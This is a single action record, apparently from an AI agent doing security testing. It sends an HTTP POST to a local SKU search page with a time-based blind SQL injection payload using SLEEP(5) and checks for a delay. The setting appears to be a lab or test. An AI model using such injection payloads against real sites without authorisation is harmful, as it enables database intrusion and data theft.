# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if search param shows time-based blind SQLi signal","directly_call_identifier":"probe_sku_search_sqli_blind","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"search=test' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- ","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"}}
```

